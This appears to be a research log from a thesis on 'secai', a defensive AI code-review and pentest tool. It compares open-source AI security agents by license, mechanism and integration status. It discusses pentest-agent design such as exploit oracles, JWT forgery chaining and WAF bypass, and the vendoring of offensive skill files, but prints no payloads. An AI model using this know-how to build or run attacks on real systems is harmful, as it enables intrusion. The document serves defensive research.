| SecOpsTM (`docs/evaluation.md`, V at the documentation level, `metrics.py` not read) | Apache-2.0 | stability across runs: Dice, the proportion of a threat present in every run, CV of threat count; they themselves report Dice 0.09-0.40 with Mistral | `run_stability` in `eval/evaluate_design.py` (formula rewritten from the description) |
| SecOpsTM (`core/debate_engine.py`) | Apache-2.0 | a Red/Blue debate; their own documentation notes it "skews negative" | not used; cited as evidence against self-critique by model |
| PentestGPT (new agent `pentestgpt_agent/`) | MIT, © 2023 Grey_D | evidence must be a verbatim quote from an action receipt recorded by the runtime (`_exact_receipt_slice`); EXPLOIT must quote the latest TEST | `ScanFinding.evidence_quote` + `quote_verified` in `keep_traceable` |
| Strix | Apache-2.0 | a finding is discarded if the cited request id does not exist (`existing_request_ids`); scope is prompt-only; container adds `NET_ADMIN`/`NET_RAW`, user is in the sudo group | an equivalent already exists (the probe id must have a response); their sandbox approach is **not** copied |
| PentAGI | MIT, © 2025 PentAGI Development Team (`EULA.md` not read) | the same repeated call in a row: on the 3rd time, returns the previous actual answer, aborts on the 7th (`repeatingDetector`); 100/20 tool calls for the general/limited agent | `MAX_STATEFUL_REPEATS`: a repeated `http_request` call on the 6th time is not sent and the previous answer is returned |
| CAI (`guardrails.py`) | MIT for the part derived from openai-agents-python **plus** a research license for `src/cai` (idea only) | `sanitize_external_content`: collapses long runs of `=`/`-` characters to defend against boundary spoofing | `wrap_artifact` collapses runs of 10+ characters |
| Shannon | AGPL-3.0 | "exploited/blocked" is schema + prompt, not deterministic authentication | idea only |
| Gemini CLI security extension | Apache-2.0 | a 5-statement filter that must all be Yes; line numbers taken from the verbatim excerpt; a `vuln_allowlist.txt` file (V at `analyze.toml`, MCP tool body not read) | **not done yet**: an allowlist for `pr_state` (proposed) |
| seclab-taskflows (GitHub) | MIT | sanitizer/input-source definitions per bug class; the required path file:line; a re-check pass confirming referenced functions actually exist | **not done yet**: `sanitizers:`, `user_inputs:` keys in `cwe_hints.yaml` (proposed) |
| oss-fuzz-gen | Apache-2.0 | tracing callers backward from the sink to the entry point, with a depth limit | **not done yet** (just now) |
| adr-compliance-benchmark | MIT (162 ADR documents under their own license, not redistributed) | an LLM answers binary/ordinal criteria, **code** computes the aggregate layer with exact arithmetic; macro-F1 0.56, kappa 0.32 | independently supports secai's design; offline re-scoring is a proposal |
| aireg-bench | **no LICENSE** in the clone (idea only) | generates documents from draft × requirement × (injected violation or "compliant"), labels correct by construction | **not done yet**: a design generator with injected bugs to measure the false-pass rate (just now) |
| Kademos | METADATA says MIT, LICENSE file says Apache-2.0 (conflicting) | regex mapping of features to ASVS chapters | only negative tests for `FEATURES` were done |

**Evaluation data.** CVEfixes (code MIT, data CC BY 4.0, attribution required; label quality unverified) is
suitable for building a "buggy PR" by reverting the fix commit; this is a proposal, **not yet done**. PrimeVul:
code MIT, data license not stated so not bundled; only its VD-S scoring method was borrowed. CyberSecEval: Llama
3.2 license, wrong problem type. XBOW validation benchmarks (Apache-2.0, 104 challenges with injected flags,
deterministic scoring, but the repo itself notes it is saturated) and Juice Shop (challenge list as answer key)
are the first choices for module 5. SEVRA-BENCH, PRWeaver, malicious-pull-requests: only seen via search
snippets, license unknown.

**Correction to §15** (from reading code instead of README): PentAGI's loop-detector is not off by default in
the code path read (thresholds 3 and 7); Strix's scope is prompt-only and does include a request-id check that
§15 did not mention; Shannon's "no exploit, no report" is a schema and prompt rule, not deterministic
authentication; PentestGPT's current agent is much closer to XBOW's approach than the old Task Tree that §15
described; CAI's license is MIT plus a research license. On the tool and network layers, in the code read for
Strix, PentAGI, PentestGPT, and Shannon, none of them enforce target scope at the tool or network layer: that is
where secai is already ahead (the client only accepts a path, the network is internal-only, the runner is not
root).

**Done after this round (with tests, not yet measured on a real model):** grounding flags for threats; a
run-to-run stability metric; module 5's evidence quote must be present in the recorded response; a limit on
`http_request` repetition; collapsing long separator runs; rejecting unfilled templates; negative tests for
feature vocabulary (no false matches found in common words).

**Taken directly from the projects above (notice given in `THIRD_PARTY_NOTICES.md`, LICENSE copied into
`third_party/`):** (1) the Gemini CLI security extension's final sentence filter (Apache-2.0), rewritten as five
boolean fields `FinalFilter` in `secai/verify.py`; **code decides**: a single "no" (or no answer) means the
finding is not reported as confirmed but becomes `needs_validation`, naming the failed sentence; (2) the rule
"intended functionality is not a vulnerability" and "only count what is achieved from the actual code", along
with requiring an attack scenario with file, line, input, and privilege (seclab-taskflows, MIT), rephrased in
`INTENDED_USE`; (3) an allowlist for PRs (idea from `vuln_allowlist.txt`), secai's own YAML format,
**`justification` mandatory**: `secai pr --allowlist FILE`, an accepted comment is not deleted but placed in a
"dropped" section with its reason. Not yet measured on a real model: it is unknown how much the five-statement
filter reduces false positives, and whether it also loses true positives (needs running
`eval/run_pr_eval.py` with a key).

## 17. Fifth research round: new projects for module 3, 4, and agent architecture (2026-11-04)

Three sub-agents read code (shallow clones, not run, not imported); licenses taken from LICENSE files. Every
mechanism below is **not yet measured** on secai's benchmark.

| Project (license, commit) | Mechanism read in code | Status in secai |
|---|---|---|
| visa/visa-vulnerability-agentic-harness (Apache-2.0 per NOTICE and header; the LICENSE file only has the preamble; `0e6f00d`) | the `missing-controls` skill (a bug is an absent control, list every location, refute if present anywhere) and `sibling-instances` (scan every location for the same pattern after confirming one bug) | **copied verbatim**, two files into `third_party/`, the `get_lens` tool of `review --agent`, the submission gate already reads `missing-controls` |
| capitalone/VulnHunter (Apache-2.0) | lists sinks first, a gate from 0 (intended behavior?) to 3 (does the attacker gain a NEW capability?), the invariant "number of verdict-table rows = number of candidates" | **partially done**: refuting `high`/`critical` must have a checkable `refutation` (`secai/verify.py`); gate 0-3 and the row-count invariant not done (secai's sequential path has always given every finding a verdict) |
| Lazarus-AI/clearwing (MIT) | ranking files (surface, impact, reachability) before spending budget; a refutation must quote file:line; finding variants | **partially done**: file ranking (`secai/file_rank.py`) and refutation must quote a line; variant-finding not done |
| openai/codex-security (Apache-2.0) | an independent audit pass with no prior hypothesis, merging results; four states `reportable/suppressed/not_applicable/deferred` | not done |
| anthropics/defending-code-reference-harness (Apache-2.0) | 3 independent verification votes, a separate policy for a split vote | not done |
| SunWeb3Sec/llm-sast-scanner | **no LICENSE file** (README says MIT): idea only, counts 100% of sinks | not used |
| OpenHands software-agent-sdk (MIT, `a6af570`) | `StuckDetector` (5 rules, warns once then stops), `LLMSummarizingCondenser` (summarizes the middle part, keeps the start and end intact, never cuts between a call and its result) | the stuck-loop rule **is done** (`AgentLoop._stuck_note`); the condenser not done (must preserve request ids and quotes) |
| hackingBuddyGPT (MIT) | a `Limits` budget tree (a child requesting more than the parent's remaining share is rejected), a planner calling a sub-agent as a tool, success as a deterministic function of command output | **partially done**: `Budget` is shared by `secai all --agent` (a child requesting too much is capped, not rejected); no planner-calls-sub-agent yet |
| Aider (Apache-2.0) / SWE-agent (MIT) | a reflection loop with a deterministic check, up to 3 times; history truncated "N lines elided" | not done |
| pentestagent (MIT) / VulnBot (MIT) | a shared notes repository with mandatory fields per type; status is self-assigned by the model, unchecked by anyone | not done; only the idea "status can only be promoted by deterministic code" was taken |
| davidmatousek/tachi (Apache-2.0, `3ecba74`) + haabe/mycelium (MIT, `d44421b`) | LLM/MCP components get an additional mandatory category; the OWASP LLM tag is kept separate from STRIDE | **done** (`Threat.owasp_llm`, `llm_check`) |
| microsoft/clarity-agent (MIT) | going through each catalog item to check applicability | not done; **CSV not copied** (the OWASP summary may carry CC BY-SA) |
| jmanico/grim-prompter (MIT) | a challenge phase requiring counter-evidence; two threats are only merged when they share the same actor and boundary | not done |

**Not used, with reasons:** hexstrike-ai (no LLM loop, manual scoring table), deep-eye (a pipeline whose
`fp_replay` treats payload reflection as evidence: weak), BugTraceAI, HackSynth, Shannon, Pentest-Swarm-AI, Cairn
(AGPL: idea only).

## 18. Sixth research round: four new project groups (2026-11-04)

Three sub-agents read code (shallow clones, not run, not imported); licenses taken from LICENSE files. Every
mechanism below is **not yet measured** on secai's benchmark. Starting source for module 4:
[Semgrep's comparison of open-source AI code security harnesses](https://semgrep.dev/blog/2026/comparing-open-source-ai-code-security-harnesses/).

**Module 4 (code review)**

| Project (license, commit) | Mechanism read in code | Status in secai |
|---|---|---|
| cisco-open/ai-deep-sast (Apache-2.0, `741a9e0`; the bundled `asvs_5.0.0.json` is CC BY-SA, not copied) | `triager.py::_build_investigation_context`: each triage pass receives the function body, 3 callers, 5 callees from a function index built by code; two tiers (checklist then deep); stops when coverage is sufficient **and** yield is declining | caller/callee context **done** (`secai/call_context.py`, the `call_context` tool); a yield-based stop criterion not done |
| google/mantis (Apache-2.0, `1e15346`) | scans every call site via grep (the index only ranks, does not limit); a cheap per-file classification first then a deeper check; a `NEEDS_RESEARCH` state instead of `FALSE_POSITIVE` when there's no match | partial: call-sites via `call_context`; the two-lane approach not done |
| vercel-labs/deepsec (Apache-2.0, `4fa6722`) | `slug-notes.ts`: one sentence of "what to check before reporting" per bug class, inserted only for the class the scanner actually touched; `buildRevalidatePrompt`: a false-positive must name a specific mitigating measure, `uncertain` is allowed as an answer | **done**: per-class notes (`sinks.CLASS_NOTES`, sentences rewritten, not copied) |
| gadievron/raptor (MIT, `8f8c992`) | a "no hedging" gate: a single "maybe/unclear" word in the reasoning marks it as unchecked; `trust_level` for entry points; 3-level variant hunting | **done** in the form "a single downgrade reason containing a hedge word can only become `uncertain`" (`agents.HEDGE`); `trust_level` **done** (`secai/trust.py`) |
| trailofbits/skills (CC BY-SA 4.0) | `fp-check` (restate the claim first, 6 gates, a table of arguments that must be refuted), `variant-analysis`, counting callers of a function changed in the diff | idea only (copyleft); not done |
| paper "Sifting the Noise" (arXiv 2601.22952) | an agent only slightly beats a plain prompt with a strong model; over-aggressive false-positive reduction loses real bugs | matches secai's own measurement (recall drops when filtering too aggressively) |

**Module 5 (pentest agent)**

| Project (license, commit) | Mechanism read in code | Status in secai |
|---|---|---|
| 0xSteph/pentest-ai (MIT, `97bc34c`) | a machine-readable `verification_recipe`, without a recipe it is only a candidate; **N/N replay**; a control pair (payload and inert sequence); honest receipt categories (`unescaped_reflection`, not labeled "XSS verified"); the scope gate covers every URL field of the recipe | **done**: N/N replay (`dynamic_scan.replay_check`, `TargetHTTP.replay`) and control twins (`secai/oracles.py`, the `run_oracle` tool); the recipe not done |
| JoasASantos/NeuroSploit (MIT, `92e8959`, Rust, read only as design reference) | the harness itself re-sends requests claimed by the agent (safe verbs only) and replaces the agent's claim with observed bytes; a per-CWE validator (baseline/attack/repeat, two-identity IDOR, a "403 vs business-logic error" authorization matrix); canary generated by the harness | replay, baseline/attack, canary, and two-identity IDOR **done** (`secai/oracles.py`); the "403 vs business-logic error" authorization matrix not done |
| Keygraph/Shannon (AGPL-3.0) | evidence levels L1–L4 (only L3+ counts as exploited), an `add_exploit` tool checking ids against a queue, `prerequisites` | idea only (AGPL), not copied |
| straylabs-ai/deadend-cli (AGPL-3.0), Buttercup (AGPL-3.0), Atlantis (LICENSE is GPL-3.0, README says MIT) | a regex-flagging validator then an LLM; the PoV must reproduce under a sanitizer (not applicable to web) | not used |

**Modules 1–3**

| Project (license, commit) | Mechanism read in code | Status in secai |
|---|---|---|
| mrwadams/stride-gpt (MIT, `17f6ebf`) | ASI01–ASI10 agentic tags: keyword-based architecture-pattern detection (RAG, multi-agent, code execution, tool/MCP, memory), each pattern requiring a certain set of items; an `OWASP_ASI` field; a synthesis gate (aggregation must link to a real threat, emergent must have checkable evidence); DFD from images and draw.io (a swimlane is a trust boundary) | `Threat.owasp_asi` **done**, `asi_check` (each component is only asked about the items its type implies), prompted in `threat_gate`; the synthesis gate and image reading not done; draw.io reading **done** (`secai/drawio.py`) |
| usnistgov/oscal-content (public domain, CC0) | the NIST SP 800-53 rev5 catalog (JSON, 10.4 MB), LOW/MODERATE/HIGH baselines | **done**: copied verbatim into `third_party/nist-800-53/`, generated `policies/nist_800_53_moderate.yaml` (156 controls) |
| oscal-compass/compliance-trestle, compliance-to-policy (Apache-2.0) | profile resolution (selecting controls by baseline), the chain requirement → rule → check → observed result | not done; idea only |
| OWASP LLM Top 10 repo (CC BY-SA 4.0) | `LLM01..LLM10` | not copied (ShareAlike); secai only uses the ids and names |
| ivan-sincek/threat-modeling-agent-skills (MIT, `e6edc3d`), emmanuelgjr/llm-threat-modeling-agents (MIT, `3a3c0df`) | a decomposition step (boundaries, entry points, controls) and a pass per environment; dedup by root cause; diffing two runs | diffing **done** (`secai threats-diff`); the decomposition step and per-environment pass not done |
| Yrek/TMSupportAgent (Business Source License 1.1) | a human-review step after extraction | not used (could not be copied) |

No open-source project was found that extracts security requirements from a document or checks a threat model's
completeness; this is "not found", not "does not exist".

## 19. Sixth and seventh research rounds: verbatim copies for modules 1, 2, 3 (2026-11-05)

Three sub-agents read code (shallow clones, not run, not imported); licenses taken from LICENSE files, I
re-verified the sources that were copied. Unlike previous rounds, this round prioritizes **copying files verbatim**
(MIT, Apache-2.0, CC0, public domain, CC BY only requiring attribution) and wiring them into the code; each source
has a LICENSE and NOTICE (see `THIRD_PARTY_NOTICES.md`).

| Module | Source (license) | Copied | Wired into |
|---|---|---|---|
| 3 | awslabs/threat-designer (Apache-2.0) | `prompts.py`: the `<quality_guidance>` block and the THREAT SOURCES/TRUST BOUNDARIES/DATA FLOWS passages | `threat_knowledge.system_addition()` into the pipeline's and agent's system prompt |
| 3 | awslabs/threat-composer (Apache-2.0) | 40 example threat sentences (STRIDE-labeled), the GenAI threat pack (37 threats tagged with OWASP LLM Top 10) | examples of how to write for each STRIDE letter; the GenAI pack only when the design mentions a language model |
| 2 | Microsoft cloud security benchmark v1 (CC BY 4.0) | the `.xlsx` table | `policies/mcsb_v1.yaml` (86 controls, mapped to NIST 800-53 r4); `design_knowledge.controls_block()` (network, identity, privilege, data, logging) for the bug-hunting step, **`--knowledge` option, off by default since not yet measured** |
| 1 | ossf/security-baseline (Apache-2.0) | 8 `OSPS-*.yaml` families and 14 mapping files | `policies/ossf_osps_baseline.yaml` (67 requirements, maturity levels 1–3, cross-referenced to SSDF, OpenCRE, CSF, SLSA, CRA…); the SA family has 4 requirements on design-document completeness |
| 1 | NIST SP 800-218 SSDF (public domain, CC0) | OSCAL JSON catalog | `policies/nist_ssdf.yaml` (42 tasks, referencing ASVS 4.0, NIST SP 800-53, CSF, SP 800-160) |

**Not copied, with reasons:** Threagile (MIT, but the 43 rules are Go code and need data fields secai's schema
does not have); mappings-explorer (Apache-2.0, 2 MB, NIST 800-53 to ATT&CK mapping, but secai's threats cite
CAPEC/CWE rather than ATT&CK so there is no place to use it yet); OpenThreatModel (CC BY-SA); CSA MAESTRO (no
LICENSE file); OpenCRE data and OWASP AI Exchange (license could not be verified); NIST's SA-8 extended items
(too abstract, easily becomes "insufficient evidence"); the CNCF whitepaper and obsTR (single author, not
copied).

**Further reading on 2026-11-06 (no code copied):** AgentGG (agentgg-dev/agentgg, Apache-2.0, TypeScript, 459
stars) has a step that verifies each finding using a model with read tools: it makes the model trace through
multiple files before concluding, treats `uncertain` as an honest result for "maybe something's there but not
sure", and when the model returns empty, writes `uncertain` with a "cut off midway" note instead of letting the
model fabricate a reason (`VALIDATION_CUT_SHORT`). secai already has the first two ideas (the agent reads across
multiple files, a downgrade step that keeps `uncertain`), and for the third idea, `retriage_tool_findings` skips a
file when the answer is cut short, i.e. keeps the prior verdict unchanged. The TypeScript code could not be
reused directly; only the idea was taken. gosec (Apache-2.0): the list of Go constructs that need checking was
taken, and a sample-code set with an expected bug count was used to measure (see `THIRD_PARTY_NOTICES.md`).
Brakeman: a custom license (GitHub reports NOASSERTION, not a standard open-source license), idea only taken,
nothing copied.

## 20. Module 5 research round: SnailSploit/Claude-Red (2026-11-14)

The most notable project found in this round: `SnailSploit/Claude-Red` (MIT, ~10,700 stars, 79 `SKILL.md` files,
23 groups — web, auth, Active Directory, wireless, cloud, mobile, AI security, exploit dev, fuzzing, C2, social
engineering...). Comparing each topic against secai's existing catalog (mostly already vendored from Strix, see
`THIRD_PARTY_NOTICES.md`):

- **Already overlapping with Strix** (nothing further copied): SQLi, XSS, SSRF, SSTI, XXE, IDOR, file upload, RCE,
  deserialization, race condition, request smuggling, open redirect, GraphQL, business logic, JWT, OAuth, mass
  assignment.
- **Out of scope for the module 5 agent** (the sandbox only runs HTTP, with no corresponding target): wireless
  (802.11, WPA2/3, EAP, WPS, BLE/Zigbee/Z-Wave/LoRa), Active Directory, mobile (Android/iOS), IoT/firmware/ICS,
  binary exploitation (stack/heap, ROP), fuzzing (libFuzzer/AFL++), post-exploitation/C2, physical social
  engineering.
- **Two topics that are genuinely new, within HTTP scope**: WAF bypass and HTTP parameter pollution — rewritten
  in secai's own words (not copied verbatim, since the format and voice differ entirely — see
  `THIRD_PARTY_NOTICES.md`), at `policies/secai_skills/vulnerabilities/waf_bypass.md` and
  `parameter_pollution.md`.

**Update, same day:** after further deliberation, the final decision was to **vendor all 79 files verbatim**, but
not as a separate tree under `third_party/claude-red/Skills/` — they are kept in `policies/claude_red_skills/`
(secai's own data tree, alongside ASVS/OSPS/SSDF/MCSB), keeping only the MIT license text at
`third_party/claude-red/LICENSE` (the same pattern already used for `pr-agent`, `reviewdog`, `reviewbench`...).
Technical details and rationale are in `THIRD_PARTY_NOTICES.md` ("SnailSploit/Claude-Red, copied unmodified into
secai's own data tree").

## 21. Research round for RQ2 at large scale: ways to reduce false positives in LLM PR review (2026-11-18)

Motivation: RQ2 has just measured the full 222/222 PRs for the first time (§4.4.3
`chuong4_ket_qua_thuc_nghiem.md`), showing that at increased scale, SAST+LLM has a *grounded* precision (0.49) and
a false-positive rate on clean PRs (0.32) **worse** than SAST alone (0.53 / 0.21) — the opposite of the "best of
both" impression suggested by the earlier, smaller 40-case sample. Looking for any project/paper that correctly
addresses this exact problem (LLM review false positives increasing at scale) that secai has not yet tried.

- **Cursor, technical blog post "Building Bugbot"** (cursor.com/blog/building-bugbot, 01/2026). Not source
  code/a paper (just a company blog post, no license needed since only the idea is taken) — per the blog, they
  run **8 parallel review passes with randomly shuffled file/diff order, then take a majority vote**, which they
  call one of the most effective improvements for reducing false positives in LLM-based PR review in a real
  product. secai currently only has one detection pass + one separate refutation pass per comment (`--verify`),
  with no multiple independent DETECTION passes followed by a vote — this is a mechanism genuinely not yet tried,
  matching exactly the problem just measured, but costing ~N times more tokens if N passes are run. **Best
  candidate to try**, noted in `docs/de_cuong.md` under "not yet done" as the next direction.
- **ZeroFalse** (arXiv:2510.02534) and **LLM4FPM** (arXiv:2411.03079v2) — confirmed to be real (see §3), but both
  need new infrastructure (data-flow trace extraction, fuller code context per finding) that secai does not yet
  have; better suited to be cited as comparative context in the thesis (ZeroFalse achieves F1 0.912 on a Java
  benchmark with an architecture close to secai's) than to implement immediately.
- **SWR-Bench** (arXiv:2509.01494, "Assessing LLM Performance in Real-World Code Review Comment Generation") —
  not security-specific, but its main conclusion (precision, not recall, is the main bottleneck of LLM-based
  review, and lack of project-specific knowledge is the main cause of false positives) matches exactly the
  pattern secai just measured — worth citing as evidence that this is a general weakness of LLM review, not a
  flaw unique to secai.
- **No other** measurement of LLM PR review at a sufficiently large scale (100+ cases) with precision/FPR
  figures directly comparable to secai's own numbers could be found — public figures vary wildly by
  model/setup (one company blog reports one model achieving 100% recall on the OWASP Benchmark, another only
  1.1%, with a warning that the model may have memorized that benchmark) — exactly the warning secai's own README
  already states about this risk, with no stronger source to cite.

## 22. Ninth research round: multi-vote, pentest agent benchmarks, LLM-generated PoCs (2026-11-20)

Motivation: the `--vote` feature (proposed in §21, Bugbot-style) has just been implemented (`vote_merge`/
`review_pr_voted` in `secai/pr_review.py`) and is in the process of being measured at the scale of 222 PRs
(blocked by quota, see `docs/changelog.md` 2026-11-20). Looking for any new research (after §21) that says more
about whether voting actually picks the right answer, and anything relevant to RQ3 (generating security tests)
and RQ5 (agent mode) not yet measured.

**Vote/ensemble for LLM review — mixed signal, worth recording as a limitation of the thesis:**
- Tencent + Fudan, ICSE 2026 SEIP, arXiv:2601.18844 (verified, see §3): a 3-round majority vote is part of a
  combined technique achieving 94-98% false-positive elimination on a real system — **supports the voting
  direction**, but does not isolate the vote's own contribution.
- M. A. Ullah, A. Serwadda, arXiv:2602.18492 (02/2026, the main experiment is on text-to-SQL rather than code
  review in general, needs careful reading before citing it as evidence for code review): argues that
  **absolute consensus (unanimity) is more sensible than majority** when the cost of wrongly accepting is higher
  than the cost of wrongly rejecting — matching exactly secai's situation (RQ2 at scale 222: SAST+LLM
  false-positives clean PRs at 0.32 vs SAST at 0.21, worse). Consensus voting also guards against *correlated*
  judge error across rounds, which majority voting does not guard against, if the rounds share the same
  model/same bias.
- A technical blog post and a personal experiment (DEV Community, running a 7B model 51 times, not peer-reviewed
  research) warns the opposite: majority voting can pick what is "repeated most often" (persistence) rather than
  what is correct, and setting the threshold too high loses exactly the rare/hard bugs that only a few rounds
  catch.

  **A concrete, low-cost proposal (infrastructure already exists, no new code needed):** `vote_merge()`/
  `review_pr_voted()` already accepts a `quorum` parameter independent of `votes` (default `votes // 2 + 1` =
  majority) but the CLI (`secai pr --vote N`) does not yet let `quorum` be set to anything other than majority.
  A cheap experiment would be comparing `--vote 3` quorum=2 (majority, currently measured) against quorum=3
  (absolute consensus) on the **same existing 40-case sample** (seed 7) — no new detection pass is needed if the
  raw data of the 3 independent passes per case is kept (currently `review_pr_voted` only returns the merged
  result; a small change is needed to log each pass separately and then merge offline with different quorums —
  **cheaper than re-running the vote since it costs no additional LLM calls**). Noted in `docs/de_cuong.md` under
  "not yet done" as the next direction for RQ2.

**RQ3 (generating security tests) — a warning and counter-evidence for the measured 4/8-valid result
(2026-11-19):**
- CyberGym, arXiv:2506.02548: the same validation method secai already uses — a PoC/test is actually run against
  the version BEFORE and AFTER the patch to confirm the bug is reproduced — **independent counter-evidence
  supporting secai's method** (not an oddly invented approach).
- PoC-Gym, arXiv:2602.04165 ("I Can't Believe It's Not a Valid Exploit"): warns that the success rate of
  LLM-generated PoCs is easily inflated by a loose measurement method — **further reason to keep the real-run
  validation step** (not trusting the LLM's own judgment alone) that secai already does, and to avoid
  over-interpreting the 4/8 figure (2026-11-19) as "50% validity" in general without stating the sample size
  clearly (1 project, 1 run).
- Another web-PoC study (arXiv:2510.10148) reports real PoCs running successfully at 8-34% depending on the CVE
  disclosure stage — similar order of magnitude to secai's measured 4/8 = 50% (higher, but a different
  benchmark/different model, not directly comparable).

**RQ5 (agent mode) — candidate benchmarks for measurement, not yet implemented:**
- AutoPenBench (arXiv:2410.03225, source code available): 33 tasks in Docker, measured by milestone rather than a
  binary success/failure — the milestone-based measurement approach could be borrowed for RQ5 instead of just
  "found N bugs". Their main finding (worth citing): a fully automated agent is mainly limited because
  **the LLM's randomness reduces reliability**, and a human-assisted version performs much better — matching
  secai's own concern that "agent mode is not yet measured".
- "Decoupled Web Penetration Testing Benchmark" (2026): separates vulnerability discovery from exploitation by
  seeding bugs with a known answer key — close to how secai's `vuln_shop` already works (seeded bugs), could be
  a comparison source when RQ5 is measured. The figures on this page are self-reported, the original paper has
  not been cross-checked.
- No open-source pentest agent tool was found that enforces scope by code (network/tool-layer allowlist)
  combined with real-run PoC validation CyberGym-style — exactly the differentiator already noted in section 2,
  still true in this round of searching.

**Could not be verified** (only via a third-party summary, original paper not read): Tencent's 94-98% figure
(different summary sources report slightly different numbers); the exact results of arXiv:2602.18492 (the main
experiment is text-to-SQL, not code review — be careful citing it as direct evidence); self-reported figures from
Argus/Pensar Apex (vendor benchmark, code not read).

## 23. Tenth research round: reading real code and direct integration (2026-11-20)

Unlike previous rounds (which only read ideas and then rewrote them), this round **clones and reads real source
code** (not taking at face value the entries recorded in §17 from the 2026-11-04 round, since those may be
outdated or mistaken), re-verifies the license via the actual `LICENSE` file in the cloned repo, then integrates
directly into secai.

**Re-verified and integrated:**

- **anthropics/defending-code-reference-harness** (Apache-2.0, confirmed with a real `LICENSE` file, commit
  `d3bea6b`, 2026-08-06) - the repo is real, not something a prior agent fabricated. `.claude/skills/triage/SKILL.md`
  section "3c. Tally votes" clearly describes: when N independent verifier passes fail to reach a majority (a
  tie, or the majority is CANNOT_VERIFY), this is an **explicit policy decision**, not a silent drop — three
  choices: `precision` (discard, default), `recall` (keep, flagged `needs_manual_test`), `ask` (ask the user).
  This is prompt/markdown for Claude Code to execute itself, not runnable Python code, so **there is nothing to
  copy verbatim** — only the idea (an explicit policy for edge cases) was taken, rewritten to fit secai's own
  voting shape (how many passes confirmed a comment group, quite different from their tally of
  TRUE/FALSE/CANNOT_VERIFY on a single, already-identified candidate).
  **Integrated:** `vote_merge()` in [`secai/pr_review.py`](../secai/pr_review.py) gained a parameter
  `near_miss_policy: str = "precision"` - **the default behavior is unchanged from before** (every existing test
  still passes unmodified); when set to `"recall"`, a candidate missing exactly 1 vote to reach quorum is kept
  instead of discarded, clearly marked in the comment body (`"(near-miss vote, kept under recall policy) ..."`).
  Exposed via the CLI as `--vote-near-miss {precision,recall}`. The `"ask"` policy (asking the user mid-run)
  **not done** - doesn't fit a batch-evaluation harness (`eval/run_pr_eval.py`) that runs non-interactively. Test:
  `tests/test_pr_tiering.py` (`test_vote_merge_near_miss_policy_*`, 4 new cases).
  **Important note for the thesis:** this parameter has NOT been measured on a real model (only unit-tested with
  fake data) - before using `--vote-near-miss recall` for any reported figures, it must be measured on the same
  existing sample (40 cases, seed 7) to know how much it changes precision/recall/FPR, the same way `--vote`
  itself was measured in §21 before being used in reporting.

- **Lazarus-AI/clearwing** (MIT, confirmed with a real `LICENSE` file, (c) 2026 Eric Hartford, commit `975c23d`,
  2026-11-05) - the repo is real, and the "variant-finding" item §17 recorded is indeed accurate (not something a
  prior agent fabricated), located at `clearwing/sourcehunt/variant_loop.py` ("Variant Hunter Loop", confirmed
  via test `tests/test_knowledge_source_entities.py::test_variant_finding_links_to_parent` and the knowledge-graph
  edge `VARIANT_OF`). Mechanism: for each confirmed finding, asks the model to generate ONE cheap regex plus a
  semantic description, then greps the entire codebase for structural matches (excluding the original finding's
  own file:line), feeding each match back into the pool as a new hypothesis ("a similar pattern was just
  confirmed at X:Y, check whether this spot has the same bug").
  **Integrated:** a new module [`secai/variant_search.py`](../secai/variant_search.py)
  (`generate_pattern`/`search_variants`/`find_variants`) - fully rewritten in secai's own style, using the
  existing `code_scan.iter_source_files` instead of reimplementing clearwing's own `os.walk`/directory-exclusion
  list (avoiding duplication, per the no-hardcoding/don't-rewrite-what-already-exists principle); no line of
  clearwing's code copied. The result of `find_variants()` is NEW `Finding`s, NOT YET verified (`verdict=None`) -
  the module only suggests places worth a second look, drawing no conclusion itself. Test:
  `tests/test_variant_search.py` (8 cases, simulated LLM via `FakeLLM.structured()`).
  **Not yet wired into the pipeline:** no CLI flag yet calls `find_variants()` (e.g. `secai review --variants`,
  run once for each `true_positive` finding after triage) - left as a next step, since wiring into
  `code_scan.py`/`review` is the pipeline currently being really measured (`eval/evaluate.py`), and risks changing
  current measured behavior if done hastily without carefully reviewing the entire triage flow.

**Decision not to integrate further (recorded to avoid repeating the research effort):**
- The 4-state model `reportable`/`suppressed`/`not_applicable`/`deferred` of **openai/codex-security**
  (Apache-2.0, confirmed with a real `LICENSE` file, commit `9b7b90c`, taken from `sdk/typescript/docs/sdk.md`
  and `cli-skills.test.ts`, TypeScript not Python) is real, exactly as §17 recorded. Not integrated into secai's
  `Finding.verdict` (currently `true_positive`/`false_positive`/`uncertain`) in this round because it is a
  wide-reaching schema change (affecting `report.py`, `eval/evaluate.py`, `store.py`, the web UI...), with higher
  risk than added value compared to the two items above - needs its own dedicated session, carefully reading
  every place `verdict` is used before changing it.

## 24. ARTEX (module 5): from a real offensive tool, taking only the artifact-chaining idea, 2026-11-28

ARTEX (BaaRai/ARTEX, AGPL-3.0) is a multi-agent pentest framework written in Go, actually being used by
cybercriminals (Microsoft/CrowdStrike track the group Storm-3358) — quite unlike the projects in sections 1-23,
which are all static-analysis or review tools. secai deliberately does not replicate this framework: this is a
thesis about a defensive tool (see "Scope of module 5" in README.md), not a multi-target automated pentest
platform.

**Read** (shallow clone into a temp directory, read-only, not run): `README.md`, `docs/ARCHITECTURE.md`, `RSI.md`, and
part of `agent/finding_workflow.go`, `agent/coverage_ledger.go`, `guard/` to understand how the pieces fit together.

**Notable architecture:**
- Two graphs linked by anchors: an asset graph (shared across tasks, "what exists") and an exploration graph
  (per task, "what was tried, what came out, why") — `exploration_anchors(node_id, asset_id)` answers both
  directions: which assets this intent touches, and which intents this asset has been tested with.
- A mandatory coverage ledger: to claim "all routes have been explored", evidence that the route space was fully
  scanned must be submitted (wordlist, parameters, method matrix) — **secai already had an equivalent mechanism
  beforehand** (`CoverageEntry`, `record_coverage`, see README section 5b, "coverage ledger"), not something newly
  learned from ARTEX.
- A worker can search other workers' transcripts, and the planner keeps a multi-step todolist across wake-ups
  — this is the part where ARTEX genuinely differs from secai: a fact produced by one step (a forged token, a
  cracked key) stays anchored in the graph and can be reused by a later step, instead of being lost right after
  the check that found it.
- `RSI.md`: a contract for prompt self-improvement — live tasks only propose, only a held-out benchmark may
  approve, the gates and scope checks sit outside the search space, the project owner approves each change. Not
  applied directly (secai has no prompt self-improvement loop yet), but a good reference if that is done later.

**Applied, idea only, much narrower than ARTEX:** `OracleResult.artifact` (secai/oracles.py) +
`ScanFinding.chained_from` (secai/models.py) — a `confirmed` oracle that produces something reusable (currently
only `jwt_weak_key_forgery`) returns it, and the agent can itself send that exact artifact to a DIFFERENT entry
point to prove real impact, linked via `chained_from`; `scan_gate` rejects a `chained_from` that does not point
to exactly one `confirmed` oracle. No planner, no todolist, no multi-tier targets, no extension of privileges
beyond the `--internal` sandbox secai already built — see docs/changelog.md (2026-11-28) and
THIRD_PARTY_NOTICES.md. **Not measured** with a real agent.

